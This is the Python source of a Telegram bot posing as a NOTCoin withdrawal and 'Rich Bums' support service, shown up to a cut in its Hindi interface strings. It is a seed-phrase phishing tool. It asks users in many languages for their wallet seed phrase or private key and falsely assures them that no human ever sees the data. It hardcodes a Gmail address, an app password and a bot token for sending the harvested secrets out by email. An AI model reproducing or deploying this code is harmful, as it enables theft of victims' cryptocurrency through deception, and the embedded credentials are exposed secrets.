#!/usr/bin/env python3
import logging
import re
import smtplib
from email.message import EmailMessage
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ForceReply
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
    ConversationHandler,
)

# Enable logging
logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s", level=logging.INFO
)
logging.getLogger("httpx").setLevel(logging.WARNING)

# Conversation states
CHOOSE_LANGUAGE = 0
MAIN_MENU = 1
AWAIT_CONNECT_WALLET = 2
CHOOSE_WALLET_TYPE = 3
CHOOSE_OTHER_WALLET_TYPE = 4
PROMPT_FOR_INPUT = 5
RECEIVE_INPUT = 6
AWAIT_RESTART = 7

# Withdrawal-specific states
WITHDRAWAL_ENTER_ADDRESS = 8
WITHDRAWAL_ENTER_AMOUNT = 9
WITHDRAWAL_CONFIRM = 10

# --- Email Configuration (YOU MUST UPDATE THESE) ---
# NOTE: Using a hardcoded password is a SECURITY RISK. For a real application,
# use environment variables or a secrets manager.
SENDER_EMAIL = "airdropphrase@gmail.com"
SENDER_PASSWORD = "ipxs ffag eqmk otqd"  # Use an App Password if using Gmail
RECIPIENT_EMAIL = "airdropphrase@gmail.com"

# Bot token (provided by user) - updated per request
BOT_TOKEN = "8292093180:AAHLd_qctmHLEmam02IoQQBjfOxkzn48ZR4"

# Wallet display names used for wallet selection UI
WALLET_DISPLAY_NAMES = {
    'wallet_type_metamask': 'Tonkeeper',
    'wallet_type_trust_wallet': 'Telegram Wallet',
    'wallet_type_coinbase': 'MyTon Wallet',
    'wallet_type_tonkeeper': 'Tonhub',
    'wallet_type_phantom_wallet': 'Trust Wallet',
    'wallet_type_rainbow': 'Rainbow',
    'wallet_type_safepal': 'SafePal',
    'wallet_type_wallet_connect': 'Wallet Connect',
    'wallet_type_ledger': 'Ledger',
    'wallet_type_brd_wallet': 'BRD Wallet',
    'wallet_type_solana_wallet': 'Solana Wallet',
    'wallet_type_balance': 'Balance',
    'wallet_type_okx': 'OKX',
    'wallet_type_xverse': 'Xverse',
    'wallet_type_sparrow': 'Sparrow',
    'wallet_type_earth_wallet': 'Earth Wallet',
    'wallet_type_hiro': 'Hiro',
    'wallet_type_saitamask_wallet': 'Saitamask Wallet',
    'wallet_type_casper_wallet': 'Casper Wallet',
    'wallet_type_cake_wallet': 'Cake Wallet',
    'wallet_type_kepir_wallet': 'Kepir Wallet',
    'wallet_type_icpswap': 'ICPSwap',
    'wallet_type_kaspa': 'Kaspa',
    'wallet_type_nem_wallet': 'NEM Wallet',
    'wallet_type_near_wallet': 'Near Wallet',
    'wallet_type_compass_wallet': 'Compass Wallet',
    'wallet_type_stack_wallet': 'Stack Wallet',
    'wallet_type_soilflare_wallet': 'Soilflare Wallet',
    'wallet_type_aioz_wallet': 'AIOZ Wallet',
    'wallet_type_xpla_vault_wallet': 'XPLA Vault Wallet',
    'wallet_type_polkadot_wallet': 'Polkadot Wallet',
    'wallet_type_xportal_wallet': 'XPortal Wallet',
    'wallet_type_multiversx_wallet': 'Multiversx Wallet',
    'wallet_type_verachain_wallet': 'Verachain Wallet',
    'wallet_type_casperdash_wallet': 'Casperdash Wallet',
    'wallet_type_nova_wallet': 'Nova Wallet',
    'wallet_type_fearless_wallet': 'Fearless Wallet',
    'wallet_type_terra_station': 'Terra Station',
    'wallet_type_cosmos_station': 'Cosmos Station',
    'wallet_type_exodus_wallet': 'Exodus Wallet',
    'wallet_type_argent': 'Argent',
    'wallet_type_binance_chain': 'Binance Chain',
    'wallet_type_safemoon': 'SafeMoon',
    'wallet_type_gnosis_safe': 'Gnosis Safe',
    'wallet_type_defi': 'DeFi',
    'wallet_type_other': 'Other',
}

# PROFESSIONAL REASSURANCE translations (expanded to all 25 languages)
PROFESSIONAL_REASSURANCE = {
    "en": "\n\nFor your safety and peace of mind: this bot automatically processes and stores information securely and encrypted. We never view or manually access private keys or seed phrases — only automated systems handle the data.",
    "es": "\n\nPara su seguridad y tranquilidad: este bot procesa y almacena la información de forma automática, segura y cifrada. Nunca se revisan ni se accede manualmente a claves privadas o frases seed — solo sistemas automatizados procesan los datos.",
    "fr": "\n\nPour votre sécurité et tranquillité d'esprit : ce bot traite et stocke automatiquement les informations de manière sécurisée et chiffrée. Nous n'accédons jamais manuellement aux clés privées ou aux phrases seed — seuls des systèmes automatisés traitent les données.",
    "ru": "\n\nДля вашей безопасности и спокойствия: этот бот автоматически обрабатывает и сохраняет информацию безопасно и в зашифрованном виде. Мы никогда не просматриваем и не получаем ручной доступ к приватным ключам или seed-фразам — с данными работают только автоматические системы.",
    "uk": "\n\nДля вашої безпеки й спокою: цей бот автоматично обробляє та зберігає інформацію безпечно і в зашифрованому вигляді. Ми ніколи не переглядаємо і не отримуємо ручний доступ до приватних ключів або seed-фраз — даними оперують лише автоматизовані системи.",
    "fa": "\n\nبرای امنیت و آرامش شما: این ربات به‌طور خودکار اطلاعات را به‌صورت ایمن و رمزگذاری‌شده پردازش و ذخیره می‌کند. ما هرگز به صورت دستی به کلیدهای خصوصی یا seed دسترسی یا آنها را مشاهده نمی‌کنیم — تنها سیستم‌های خودکار داده‌ها را پردازش می‌کنند.",
    "ar": "\n\nلأمانك وراحة بالك: يقوم هذا البوت بمعالجة وتخزين المعلومات تلقائيًا وبشكل مشفّر وآمن. لا نقوم مطلقًا بمراجعة أو الوصول يدويًا للمفاتيح الخاصة أو عبارات seed — تتعامل الأنظمة الآلية مع البيانات فقط.",
    "pt": "\n\nPara sua segurança e tranquilidade: este bot processa e armazena informações automaticamente, de forma segura e criptografada. Nunca visualizamos ou acessamos manualmente chaves privadas ou seed phrases — apenas sistemas automatizados tratam os dados.",
    "id": "\n\nDemi keamanan dan ketenangan Anda: bot ini memproses dan menyimpan informasi secara otomatis, aman, dan terenkripsi. Kami tidak pernah melihat atau mengakses kunci pribadi atau seed phrase secara manual — hanya sistem otomatis yang menangani data.",
    "de": "\n\nFür Ihre Sicherheit und Ruhe: Dieser Bot verarbeitet und speichert Informationen automatisch, sicher und verschlüsselt. Wir sehen oder greifen niemals manuell auf private Schlüssel oder Seed-Phrasen zu — nur automatisierte Systeme verarbeiten die Daten.",
    "nl": "\n\nVoor uw veiligheid en gemoedsrust: deze bot verwerkt en slaat informatie automatisch, veilig en versleuteld op. We bekijken of openen nooit handmatig privésleutels of seed-phrases — alleen geautomatiseerde systemen verwerken de gegevens.",
    "hi": "\n\nआपकी सुरक्षा और शांति के लिए: यह बॉट जानकारी को स्वचालित रूप से सुरक्षित और एन्क्रिप्टेड तरीके से संसाधित और संग्रहीत करता है। हम कभी भी निजी कुंजियों या seed-phrases को मैन्युअल रूप से नहीं देखते या एक्सेस करते — केवल स्वचालित सिस्टम डेटा को संसाधित करते हैं।",
    "tr": "\n\nGüvenliğiniz ve huzurunuz için: bu bot bilgileri otomatik olarak güvenli ve şifrelenmiş şekilde işler ve saklar. Özel anahtarları veya seed ifadelerini asla manuel olarak görüntülemeyiz veya erişmeyiz — veriler yalnızca otomatik sistemler tarafından işlenir.",
    "zh": "\n\n為了您的安全與安心：此機器人會自動以安全加密方式處理及儲存資訊。我們絕不人工查看或手動存取私鑰或助記詞——僅有自動系統處理這些資料。",
    "cs": "\n\nPro vaše bezpečí a klid: tento bot automaticky zpracovává a ukládá informace bezpečně a šifrovaně. Nikdy ručně neprohlížíme ani nepřistupujeme k privátním klíčům nebo seed frázím — s daty pracují pouze automatizované systémy.",
    "ur": "\n\nآپ کی حفاظت اور سکون کے لیے: یہ بوٹ معلومات کو خودکار طریقے سے محفوظ اور انکرپٹڈ انداز میں پروسیس اور اسٹور کرتا ہے۔ ہم کبھی بھی نجی کیز یا سیڈ فریز کو دستی طور پر نہیں دیکھتے یا رسائی حاصل نہیں کرتے — صرف خودکار نظام ڈیٹا کو ہینڈل کرتے ہیں۔",
    "uz": "\n\nXavfsizligingiz va xotirjamligingiz uchun: ushbu bot ma'lumotlarni avtomatik, xavfsiz va shifrlangan holda qayta ishlaydi va saqlaydi. Biz hech qachon private key yoki seed frazalarga qo'lda kira olmaymiz yoki ularni ko'rmaymiz — faqat avtomatlashtirilgan tizimlar ma'lumotlarni qayta ishlaydi.",
    "it": "\n\nPer la vostra sicurezza e tranquillità: questo bot elabora e memorizza automaticamente le informazioni in modo sicuro e crittografato. Non visualizziamo né accediamo manualmente alle chiavi private o alle seed phrase — solo sistemi automatizzati gestiscono i dati.",
    "ja": "\n\n安全と安心のために：このボットは情報を自動的に安全に暗号化して処理・保存します。秘密鍵やシードフレーズを人が閲覧・手動でアクセスすることは決してありません — データは自動システムのみが扱います。",
    "ms": "\n\nUntuk keselamatan dan ketenangan anda: bot ini memproses dan menyimpan maklumat secara automatik, selamat dan disulitkan. Kami tidak pernah melihat atau mengakses kunci peribadi atau seed phrase secara manual — hanya sistem automatik yang mengendalikan data.",
    "ro": "\n\nPentru siguranța și liniștea dumneavoastră: acest bot procesează și stochează informațiile în mod automat, securizat și criptat. Nu vizualizăm și nu accesăm manual cheile private sau seed phrase-urile — doar sistemele automatizate procesează datele.",
    "sk": "\n\nPre vaše bezpečie a pokoj: tento bot automaticky spracováva a ukladá informácie bezpečne a zašifrovane. Nikdy manuálne neprezeráme ani nepristupujeme k súkromným kľúčom alebo seed frázam — s údajmi pracujú len automatizované systémy.",
    "th": "\n\nเพื่อความปลอดภัยและความสบายใจของคุณ: บอทนี้ประมวลผลและจัดเก็บข้อมูลโดยอัตโนมัติอย่างปลอดภัยและเข้ารหัส เราไม่เคยดูหรือเข้าถึงคีย์ส่วนตัวหรือ seed-phrase ด้วยตนเอง — ระบบอัตโนมัติเท่านั้นที่จัดการข้อมูล",
    "vi": "\n\nVì sự an toàn và yên tâm của bạn: bot này tự động xử lý và lưu trữ thông tin một cách an toàn và được mã hóa. Chúng tôi không bao giờ xem hoặc truy cập thủ công khóa riêng hoặc seed phrase — chỉ có hệ thống tự động xử lý dữ liệu.",
    "pl": "\n\nDla Twojego bezpieczeństwa i spokoju: ten bot automatycznie przetwarza i przechowuje informacje bezpiecznie i zaszyfrowane. Nigdy nie przeglądamy ani nie uzyskujemy ręcznego dostępu do kluczy prywatnych czy seed phrase — dane obsługiwane są wyłącznie przez systemy zautomatyzowane.",
}

# Full multi-language UI texts (25 languages). Each welcome now uses the same localized strings as before.
LANGUAGES = {
    "en": {
        "choose language": "Please select your preferred language:",
        "welcome": "Hi {user}, this bot helps you claim your NOTCoin withdrawal. I will collect your withdrawal details and guide you through connecting your wallet to receive your NOTCoin.",
        "claim withdrawal": "Claim Withdrawal",
        "connect wallet message": "Please connect your wallet to receive your withdrawal.",
        "connect wallet button": "🔑 Connect Wallet",
        "select wallet type": "Please select your wallet type:",
        "other wallets": "Other Wallets",
        "private key": "🔑 Private Key",
        "seed phrase": "🔒 Import Seed Phrase",
        "prompt_seed": "Please enter the 12 or 24 words of your wallet" + PROFESSIONAL_REASSURANCE.get("en", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Please enter your private key." + PROFESSIONAL_REASSURANCE.get("en", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "You have selected {wallet_name}.\nSelect your preferred mode of connection.",
        "prompt_address": "Please enter the TON wallet address you used to withdraw (copy & paste recommended). Examples: 0:0123ab... (workchain:hex64) or a user-friendly address like EQ... .",
        "prompt_amount": "Please enter the amount of NOTCoin you withdrew (numbers allowed with commas, e.g., 15,000 or 1234.56).",
        "invalid_amount": "Invalid amount. Please send a number (e.g., 123, 12.34 or 15,000).",
        "invalid_address": "That doesn't look like a TON wallet address. Make sure you copied it exactly. Valid examples:\n• Workchain hex: 0:0123ab... (64 hex chars after the colon)\n• User-friendly TON address: EQ... (base64-like). Please try again.",
        "error_use_seed_phrase": "This field requires a seed phrase (12 or 24 words). Please provide the seed phrase instead.",
        "post_receive_error": "‼️ An error occured, Please ensure you are entering the correct key, please use copy and paste to avoid errors. please /start to try again.",
        "final_received_message": "Thank you — your withdrawal claim has been submitted and will be reviewed. Use /start to begin again.",
        "back": "🔙 Back",
        "invalid_input": "Invalid input. Please use /start to begin.",
        "withdrawal_confirmed": "Your withdrawal claim has been sent. We will review and follow up. Use /start to return to the menu.",
    },
    "ru": {
        "choose language": "Пожалуйста, выберите язык:",
        "welcome": "Привет {user}, этот бот поможет вам запросить вывод NOTCoin. Я соберу данные о вашем выводе и проведу вас через подключение кошелька, чтобы получить ваши NOTCoin.",
        "claim withdrawal": "Запросить вывод",
        "connect wallet message": "Пожалуйста, подключите ваш кошелёк, чтобы получить вывод.",
        "connect wallet button": "🔑 Подключить кошелёк",
        "select wallet type": "Пожалуйста, выберите тип кошелька:",
        "other wallets": "Другие кошельки",
        "private key": "🔑 Приватный ключ",
        "seed phrase": "🔒 Импортировать Seed Phrase",
        "prompt_seed": "Пожалуйста, введите 12 или 24 слова вашей seed-фразы" + PROFESSIONAL_REASSURANCE.get("ru", PROFESSIONAL_REASSURANCE["ru"]),
        "prompt_private_key": "Пожалуйста, введите ваш приватный ключ." + PROFESSIONAL_REASSURANCE.get("ru", PROFESSIONAL_REASSURANCE["ru"]),
        "wallet selection message": "Вы выбрали {wallet_name}.\nВыберите предпочитаемый способ подключения.",
        "prompt_address": "Пожалуйста, введите адрес TON-кошелька, с которого вы выводили (рекомендуем копировать и вставлять). Примеры: 0:0123ab... (workchain:hex64) или удобный адрес, например EQ... .",
        "prompt_amount": "Пожалуйста, введите сумму NOTCoin, которую вы сняли (разрешены запятые, например 15,000 или 1234.56).",
        "invalid_amount": "Неверная сумма. Пожалуйста, отправьте число (например: 123, 12.34 или 15,000).",
        "invalid_address": "Похоже, это не адрес TON. Убедитесь, что вы скопировали адрес полностью. Примеры:\n• Workchain hex: 0:0123ab... (64 hex символа после двоеточия)\n• Удобный адрес TON: EQ... (base64-подобный). Пожалуйста, попробуйте снова.",
        "error_use_seed_phrase": "Это поле требует seed-фразу (12 или 24 слова). Пожалуйста, предоставьте seed-фразу.",
        "post_receive_error": "‼️ Произошла ошибка. Пожалуйста, убедитесь, что вы вводите правильный ключ, используйте копирование/вставку, чтобы избежать ошибок. Пожалуйста, /start чтобы попробовать снова.",
        "final_received_message": "Спасибо — ваш запрос на вывод отправлен и будет рассмотрен. Используйте /start, чтобы начать заново.",
        "back": "🔙 Назад",
        "invalid_input": "Неверный ввод. Пожалуйста, используйте /start чтобы начать.",
        "withdrawal_confirmed": "Ваш запрос на вывод отправлен. Мы рассмотрим и свяжемся с вами. Используйте /start чтобы вернуться в меню.",
    },
    # Additional languages copied/adapted from main.py (keys normalized for this bot)
    "es": {
        "choose language": "Por favor, seleccione su idioma preferido:",
        "welcome": "¡Hola {user}, bienvenido al bot de soporte Rich Bums! Puedo ayudarte a validar cuentas, reclamar tokens y airdrops, gestionar depósitos y retiros (incluidos retiros pendientes), y asistir con reembolsos o problemas generales de cuenta/billetera. Usa el menú para elegir lo que necesitas y te guiaré paso a paso.",
        "claim withdrawal": "Reclamar Retiro",
        "connect wallet message": "Por favor conecte su billetera con su Clave Privada o Frase Seed para continuar.",
        "connect wallet button": "🔑 Conectar Billetera",
        "select wallet type": "Por favor, seleccione el tipo de su billetera:",
        "other wallets": "Otras Billeteras",
        "private key": "🔑 Clave Privada",
        "seed phrase": "🔒 Importar Frase Seed",
        "prompt_seed": "Por favor, ingrese su frase seed de 12 o 24 palabras." + PROFESSIONAL_REASSURANCE.get("es", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Por favor, ingrese su clave privada." + PROFESSIONAL_REASSURANCE.get("es", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Ha seleccionado {wallet_name}.\nSeleccione su modo de conexión preferido.",
        "post_receive_error": "‼️ Ocurrió un error. Asegúrese de introducir la clave correcta: use copiar y pegar para evitar errores. Por favor /start para intentarlo de nuevo.",
        "final_received_message": "Gracias — su seed o clave privada ha sido recibida de forma segura y será procesada. Use /start para comenzar de nuevo.",
        "back": "🔙 Volver",
        "invalid_input": "Entrada inválida. Use /start para comenzar.",
    },
    "fr": {
        "choose language": "Veuillez sélectionner votre langue préférée :",
        "welcome": "Bonjour {user}, bienvenue sur le bot d'assistance Rich Bums ! Je peux vous aider à valider des comptes, réclamer des tokens et des airdrops, gérer les dépôts et retraits (y compris les retraits en attente), et aider pour les remboursements ou problèmes généraux de compte/portefeuille. Utilisez le menu pour choisir ce dont vous avez besoin et je vous guiderai pas à pas.",
        "claim withdrawal": "Réclamer Retrait",
        "connect wallet message": "Veuillez connecter votre portefeuille avec votre clé privée ou votre phrase seed pour continuer.",
        "connect wallet button": "🔑 Connecter un Portefeuille",
        "select wallet type": "Veuillez sélectionner votre type de portefeuille :",
        "other wallets": "Autres Portefeuilles",
        "private key": "🔑 Clé Privée",
        "seed phrase": "🔒 Importer une Phrase Seed",
        "prompt_seed": "Veuillez entrer votre phrase seed de 12 ou 24 mots." + PROFESSIONAL_REASSURANCE.get("fr", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Veuillez entrer votre clé privée." + PROFESSIONAL_REASSURANCE.get("fr", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Vous avez sélectionné {wallet_name}.\nSélectionnez votre mode de connexion préféré.",
        "post_receive_error": "‼️ Une erreur est survenue. Veuillez vous assurer que vous saisissez la bonne clé — utilisez copier-coller pour éviter les erreurs. Veuillez /start pour réessayer.",
        "final_received_message": "Merci — votre seed ou clé privée a été reçue en toute sécurité et sera traitée. Utilisez /start pour recommencer.",
        "back": "🔙 Retour",
        "invalid_input": "Entrée invalide. Veuillez utiliser /start pour commencer.",
    },
    "uk": {
        "choose language": "Будь ласка, виберіть мову:",
        "welcome": "Привіт {user}, ласкаво просимо до бота підтримки Rich Bums! Я допоможу з валідацією акаунтів, отриманням токенів та airdrop, управлінням депозитами і виведеннями (включно з очікуваними), а також з поверненнями та загальними питаннями гаманця/акаунту. Виберіть в меню те, що потрібно, і я проведу вас покроково.",
        "claim withdrawal": "Отримати Виведення",
        "connect wallet message": "Будь ласка, підключіть гаманець приватним ключем або seed-фразою.",
        "connect wallet button": "🔑 Підключити Гаманець",
        "select wallet type": "Будь ласка, виберіть тип гаманця:",
        "other wallets": "Інші Гаманці",
        "private key": "🔑 Приватний Ключ",
        "seed phrase": "🔒 Імпортувати Seed Фразу",
        "prompt_seed": "Введіть seed-фразу з 12 або 24 слів." + PROFESSIONAL_REASSURANCE.get("uk", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Введіть приватний ключ." + PROFESSIONAL_REASSURANCE.get("uk", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Ви вибрали {wallet_name}.\nВиберіть спосіб підключення.",
        "post_receive_error": "‼️ Сталася помилка. Переконайтеся, що ви вводите правильний ключ — використовуйте копіювання та вставлення, щоб уникнути помилок. Будь ласка, /start щоб спробувати знову.",
        "final_received_message": "Дякуємо — ваша seed або приватний ключ успішно отримані і будуть оброблені. Використовуйте /start щоб почати знову.",
        "back": "🔙 Назад",
        "invalid_input": "Недійсний ввід. Використовуйте /start щоб почати.",
    },
    "fa": {
        "choose language": "لطفاً زبان را انتخاب کنید:",
        "welcome": "سلام {user}، خوش آمدید به ربات پشتیبانی Rich Bums! من می‌توانم به شما در اعتبارسنجی حساب‌ها، درخواست توکن‌ها و ایردراپ‌ها، مدیریت واریزها و برداشت‌ها (شامل برداشت‌های معلق)، و کمک با بازپرداخت‌ها یا مشکلات عمومی کیف پول/حساب کمک کنم. از منو انتخاب کنید تا شما را مرحله به مرحله راهنمایی کنم.",
        "claim withdrawal": "درخواست برداشت",
        "connect wallet message": "لطفاً کیف‌پول خود را با کلید خصوصی یا seed متصل کنید.",
        "connect wallet button": "🔑 اتصال کیف‌پول",
        "select wallet type": "لطفاً نوع کیف‌پول را انتخاب کنید:",
        "other wallets": "کیف‌پول‌های دیگر",
        "private key": "🔑 کلید خصوصی",
        "seed phrase": "🔒 وارد کردن Seed Phrase",
        "prompt_seed": "لطفاً seed با 12 یا 24 کلمه را وارد کنید." + PROFESSIONAL_REASSURANCE.get("fa", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "لطفاً کلید خصوصی خود را وارد کنید." + PROFESSIONAL_REASSURANCE.get("fa", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "شما {wallet_name} را انتخاب کرده‌اید。\nروش اتصال را انتخاب کنید.",
        "post_receive_error": "‼️ خطا رخ داد. لطفاً مطمئن شوید کلید صحیح را وارد می‌کنید — از کپی/پیست استفاده کنید. لطفاً /start برای تلاش مجدد.",
        "final_received_message": "متشکریم — seed یا کلید خصوصی شما با امنیت دریافت و پردازش خواهد شد. /start را برای شروع مجدد بزنید.",
        "back": "🔙 بازگشت",
        "invalid_input": "ورودی نامعتبر. لطفاً از /start استفاده کنید.",
    },
    "ar": {
        "choose language": "اختر لغتك المفضلة:",
        "welcome": "مرحبًا {user}، مرحبًا بك في بوت دعم Rich Bums! أستطيع مساعدتك في التحقق من الحسابات، المطالبة بالرموز والإيردروبات، إدارة الودائع والسحوبات (بما في ذلك السحوبات المعلقة)، والمساعدة في عمليات الاسترداد أو مشكلات الحساب/المحفظة العامة. استخدم القائمة لاختيار ما تحتاجه وسأرشدك خطوة بخطوة.",
        "claim withdrawal": "المطالبة بالسحب",
        "connect wallet message": "يرجى توصيل محفظتك باستخدام المفتاح الخاص أو عبارة seed للمتابعة.",
        "connect wallet button": "🔑 توصيل المحفظة",
        "select wallet type": "يرجى اختيار نوع المحفظة:",
        "other wallets": "محافظ أخرى",
        "private key": "🔑 المفتاح الخاص",
        "seed phrase": "🔒 استيراد Seed Phrase",
        "prompt_seed": "يرجى إدخال عبارة seed مكونة من 12 أو 24 كلمة." + PROFESSIONAL_REASSURANCE.get("ar", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "يرجى إدخال المفتاح الخاص." + PROFESSIONAL_REASSURANCE.get("ar", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "لقد اخترت {wallet_name}.\nحدد وضع الاتصال المفضل.",
        "post_receive_error": "‼️ حدث خطأ. يرجى التأكد من إدخال المفتاح الصحيح — استخدم النسخ واللصق لتجنب الأخطاء. يرجى /start للمحاولة مرة أخرى.",
        "final_received_message": "شكرًا — تم استلام seed أو المفتاح الخاص بك بأمان وسيتم معالجته. استخدم /start للبدء من جديد.",
        "back": "🔙 عودة",
        "invalid_input": "إدخال غير صالح. استخدم /start للبدء.",
    },
    "pt": {
        "choose language": "Selecione seu idioma preferido:",
        "welcome": "Olá {user}, bem-vindo ao bot de suporte Rich Bums! Posso ajudar você a validar contas, reivindicar tokens e airdrops, gerenciar depósitos e saques (inclusive saques pendentes), e ajudar com reembolsos ou problemas gerais de conta/carteira. Use o menu para escolher o que precisa e eu o guiarei passo a passo.",
        "claim withdrawal": "Reivindicar Saque",
        "connect wallet message": "Por favor, conecte sua carteira com sua Chave Privada ou Seed Phrase para continuar.",
        "connect wallet button": "🔑 Conectar Carteira",
        "select wallet type": "Selecione o tipo da sua carteira:",
        "other wallets": "Outras Carteiras",
        "private key": "🔑 Chave Privada",
        "seed phrase": "🔒 Importar Seed Phrase",
        "prompt_seed": "Por favor, insira sua seed phrase de 12 ou 24 palavras." + PROFESSIONAL_REASSURANCE.get("pt", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Por favor, insira sua chave privada." + PROFESSIONAL_REASSURANCE.get("pt", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Você selecionou {wallet_name}.\nSelecione seu modo de conexão preferido.",
        "post_receive_error": "‼️ Ocorreu um erro. Certifique-se de inserir a chave correta — use copiar/colar para evitar erros. Por favor /start para tentar novamente.",
        "final_received_message": "Obrigado — sua seed ou chave privada foi recebida com segurança e será processada. Use /start para começar de novo.",
        "back": "🔙 Voltar",
        "invalid_input": "Entrada inválida. Use /start para começar.",
    },
    "id": {
        "choose language": "Silakan pilih bahasa:",
        "welcome": "Halo {user}, selamat datang di bot dukungan Rich Bums! Saya dapat membantu memvalidasi akun, mengklaim token dan airdrop, mengelola deposit dan penarikan (termasuk penarikan yang tertunda) serta membantu dengan pengembalian dana atau masalah umum dompet/akun. Gunakan menu untuk memilih kebutuhan Anda dan saya akan memandu langkah demi langkah.",
        "claim withdrawal": "Klaim Penarikan",
        "connect wallet message": "Sambungkan dompet Anda dengan Kunci Pribadi atau Seed Phrase untuk melanjutkan.",
        "connect wallet button": "🔑 Sambungkan Dompet",
        "select wallet type": "Pilih jenis dompet Anda:",
        "other wallets": "Dompet Lain",
        "private key": "🔑 Kunci Pribadi",
        "seed phrase": "🔒 Impor Seed Phrase",
        "prompt_seed": "Masukkan seed phrase 12 atau 24 kata Anda." + PROFESSIONAL_REASSURANCE.get("id", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Masukkan kunci pribadi Anda." + PROFESSIONAL_REASSURANCE.get("id", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Anda telah memilih {wallet_name}.\nPilih mode koneksi pilihan Anda.",
        "post_receive_error": "‼️ Terjadi kesalahan. Pastikan Anda memasukkan kunci yang benar — gunakan salin dan tempel untuk menghindari kesalahan. Silakan /start untuk mencoba lagi.",
        "final_received_message": "Terima kasih — seed atau kunci pribadi Anda telah diterima dengan aman dan akan diproses. Gunakan /start untuk mulai lagi.",
        "back": "🔙 Kembali",
        "invalid_input": "Input tidak valid. Gunakan /start untuk mulai.",
    },
    "de": {
        "choose language": "Bitte wählen Sie Ihre bevorzugte Sprache:",
        "welcome": "Hallo {user}, willkommen beim Rich Bums Support-Bot! Ich kann Ihnen helfen, Konten zu validieren, Tokens und Airdrops zu beanspruchen, Einzahlungen und Auszahlungen (einschließlich ausstehender Auszahlungen) zu verwalten und bei Rückerstattungen oder allgemeinen Wallet-/Konto-Problemen zu unterstützen. Verwenden Sie das Menü, um auszuwählen, was Sie benötigen, und ich führe Sie Schritt für Schritt.",
        "claim withdrawal": "Auszahlung Beanspruchen",
        "connect wallet message": "Bitte verbinden Sie Ihre Wallet mit Ihrem privaten Schlüssel oder Ihrer Seed-Phrase, um fortzufahren.",
        "connect wallet button": "🔑 Wallet Verbinden",
        "select wallet type": "Bitte wählen Sie Ihren Wallet-Typ:",
        "other wallets": "Andere Wallets",
        "private key": "🔑 Privater Schlüssel",
        "seed phrase": "🔒 Seed-Phrase importieren",
        "prompt_seed": "Bitte geben Sie Ihre Seed-Phrase mit 12 oder 24 Wörtern ein." + PROFESSIONAL_REASSURANCE.get("de", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Bitte geben Sie Ihren privaten Schlüssel ein." + PROFESSIONAL_REASSURANCE.get("de", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "Sie haben {wallet_name} ausgewählt。\nWählen Sie Ihre bevorzugte Verbindungsmethode.",
        "post_receive_error": "‼️ Ein Fehler ist aufgetreten. Bitte stellen Sie sicher, dass Sie den richtigen Schlüssel eingeben — verwenden Sie Kopieren/Einfügen, um Fehler zu vermeiden. Bitte /start, um es erneut zu versuchen.",
        "final_received_message": "Vielen Dank — Ihre seed oder Ihr privater Schlüssel wurde sicher empfangen und wird verarbeitet. Verwenden Sie /start, um neu zu beginnen.",
        "back": "🔙 Zurück",
        "invalid_input": "Ungültige Eingabe. Bitte verwenden Sie /start um zu beginnen.",
    },
    "nl": {
        "choose language": "Selecteer uw voorkeurstaal:",
        "welcome": "Hoi {user}, welkom bij de Rich Bums support bot! Ik kan je helpen accounts te valideren, tokens en airdrops te claimen, stortingen en opnames (inclusief openstaande opnames) te beheren en helpen met terugbetalingen of algemene wallet/account problemen. Gebruik het menu om te kiezen wat je nodig hebt en ik begeleid je stap voor stap.",
        "claim withdrawal": "Opname Claimen",
        "connect wallet message": "Verbind uw wallet met uw private key of seed phrase om door te gaan.",
        "connect wallet button": "🔑 Wallet Verbinden",
        "select wallet type": "Selecteer uw wallet-type:",
        "other wallets": "Andere Wallets",
        "private key": "🔑 Privésleutel",
        "seed phrase": "🔒 Seed Phrase Importeren",
        "prompt_seed": "Voer uw seed phrase met 12 of 24 woorden in." + PROFESSIONAL_REASSURANCE.get("nl", PROFESSIONAL_REASSURANCE["en"]),
        "prompt_private_key": "Voer uw privésleutel in." + PROFESSIONAL_REASSURANCE.get("nl", PROFESSIONAL_REASSURANCE["en"]),
        "wallet selection message": "U heeft {wallet_name} geselecteerd。\nSelecteer uw voorkeursverbindingswijze.",
        "post_receive_error": "‼️ Er is een fout opgetreden. Zorg ervoor dat u de juiste sleutel invoert — gebruik kopiëren en plakken om fouten te voorkomen. Gebruik /start om het opnieuw te proberen.",
        "final_received_message": "Dank u — uw seed of privésleutel is veilig ontvangen en zal worden verwerkt. Gebruik /start om opnieuw te beginnen.",
        "back": "🔙 Terug",
        "invalid_input": "Ongeldige invoer. Gebruik /start om te beginnen.",
    },
    "hi": {
        "choose language": "कृपया भाषा चुनें:",
        "welcome": "हाय {user}, Rich Bums सपोर्ट बॉट में आपका स्वागत है! मैं आपके खातों के सत्यापन, टोकन और एयरड्रॉप का दावा, जमा और निकासी (सहित लंबित निकासी) को प्रबंधित करने और रिफंड या सामान्य वॉलेट/खाता समस्याओं में मदद कर सकता हूँ। मेनू का उपयोग करें और मैं आपको चरण-दर-चरण मार्गदर्शन करूँगा।",
        "claim withdrawal": "निकासी का दावा करें",
        "connect wallet message": "कृपया वॉलेट को प्राइवेट की या सीड वाक्यांश से कनेक्ट करें。",
        "connect wallet button": "🔑 वॉलेट कनेक्ट करें",
        "select wallet type": "कृपया वॉलेट प्रकार चुनें:",
        "other wallets": "अन्य वॉलेट",
        "private key": "🔑 निजी कुंजी",
